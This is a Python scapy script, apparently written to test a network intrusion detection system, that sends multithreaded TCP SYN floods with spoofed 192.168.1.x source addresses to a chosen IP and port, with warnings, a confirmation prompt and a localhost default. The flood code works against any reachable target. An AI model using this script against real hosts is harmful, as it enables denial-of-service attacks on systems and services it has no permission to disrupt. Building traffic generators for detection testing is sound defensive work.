"""
Simple DDoS test script for NIDS testing.
This script generates a controlled amount of TCP SYN packets to simulate a DDoS attack.
WARNING: Use only for testing on your own network/machine.
"""

from scapy.all import *
import threading
import time
import argparse
import logging
from typing import Optional
import sys
import os
from pathlib import Path
import socket
import random

# Add src directory to Python path
sys.path.append(str(Path(__file__).parent.parent / 'src'))

# Configure logging
logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(levelname)s - %(message)s')
logger = logging.getLogger(__name__)

class DDoSTest:
    """Controlled DDoS test for NIDS evaluation"""
    
    def __init__(self, target_ip: str, target_port: int = 80, 
                 duration: int = 10, intensity: str = 'low'):
        """
        Initialize DDoS test
        
        Args:
            target_ip: Target IP address (use localhost for testing)
            target_port: Target port number
            duration: Test duration in seconds
            intensity: Attack intensity (low, medium, high)
        """
        self.target_ip = target_ip
        self.target_port = target_port
        self.duration = duration
        
        # Set packets per second based on intensity
        self.pps = {
            'low': 100,    # 100 packets per second
            'medium': 500,  # 500 packets per second
            'high': 1000    # 1000 packets per second
        }[intensity]
        
        self.stop_flag = threading.Event()
    
    def generate_packet(self) -> IP:
        """Generate a single SYN packet"""
        # Use random source port and IP
        src_port = random.randint(1024, 65535)
        src_ip = f"192.168.1.{random.randint(2, 254)}"
        
        # Create SYN packet
        return IP(src=src_ip, dst=self.target_ip) / \
               TCP(sport=src_port, dport=self.target_port, flags="S")
    
    def send_packets(self):
        """Send packets at specified rate"""
        logger.info(f"Starting packet transmission at {self.pps} packets/sec")
        interval = 1.0 / self.pps
        
        start_time = time.time()
        packets_sent = 0
        
        while not self.stop_flag.is_set() and \
              time.time() - start_time < self.duration:
            try:
                # Send packet
                send(self.generate_packet(), verbose=False)
                packets_sent += 1
                
                # Sleep for the interval
                time.sleep(interval)
                
            except Exception as e:
                logger.error(f"Error sending packet: {e}")
                break
        
        logger.info(f"Sent {packets_sent} packets in {time.time() - start_time:.2f} seconds")
    
    def send_syn_flood(self, packets_per_sec):
        """Send SYN flood packets to target"""
        start_time = time.time()
        packets_sent = 0
        
        while time.time() - start_time < self.duration:
            try:
                # Create IP packet
                ip = IP(
                    src=f"192.168.1.{random.randint(1, 254)}", 
                    dst=self.target_ip
                )
                
                # Create TCP SYN packet
                tcp = TCP(
                    sport=random.randint(1024, 65535),
                    dport=self.target_port,
                    flags="S",
                    seq=random.randint(1000000000, 2000000000)
                )
                
                # Send packet
                send(ip/tcp, verbose=False)
                packets_sent += 1
                
                # Calculate sleep time to maintain rate
                elapsed = time.time() - start_time
                expected_packets = elapsed * packets_per_sec
                if packets_sent > expected_packets:
                    time.sleep(0.001)  # Small delay to prevent overwhelming
                    
            except Exception as e:
                logger.error(f"Error sending packet: {e}")
                
        return packets_sent
    
    def run(self):
        """Run the DDoS test"""
        logger.info(f"Starting DDoS test against {self.target_ip}:{self.target_port}")
        logger.info(f"Duration: {self.duration} seconds, Intensity: {self.pps} pps")
        
        # Start multiple threads for more intense traffic
        threads = []
        num_threads = 4  # Use multiple threads
        
        logger.info(f"Starting packet transmission with {num_threads} threads")
        start_time = time.time()
        
        for _ in range(num_threads):
            thread = threading.Thread(
                target=self.send_syn_flood,
                args=(self.pps // num_threads,)
            )
            threads.append(thread)
            thread.start()
        
        # Wait for all threads to complete
        for thread in threads:
            thread.join()
        
        elapsed = time.time() - start_time
        logger.info(f"DDoS test completed")

def main():
    """Main function to run DDoS test"""
    parser = argparse.ArgumentParser(description='DDoS Test Tool for NIDS')
    parser.add_argument('--target', default='127.0.0.1',
                      help='Target IP address (default: 127.0.0.1)')
    parser.add_argument('--port', type=int, default=80,
                      help='Target port (default: 80)')
    parser.add_argument('--duration', type=int, default=10,
                      help='Test duration in seconds (default: 10)')
    parser.add_argument('--intensity', choices=['low', 'medium', 'high'],
                      default='low', help='Attack intensity (default: low)')
    
    args = parser.parse_args()
    
    # Print warning
    print("\n" + "="*60)
    print("WARNING: This tool is for testing purposes only!")
    print("Use only on networks and systems you own or have permission to test.")
    print("="*60 + "\n")
    
    # Get user confirmation
    confirm = input("Do you want to proceed? (yes/no): ")
    if confirm.lower() != 'yes':
        print("Test cancelled")
        return
    
    # Run test
    test = DDoSTest(args.target, args.port, args.duration, args.intensity)
    test.run()

if __name__ == "__main__":
    main()
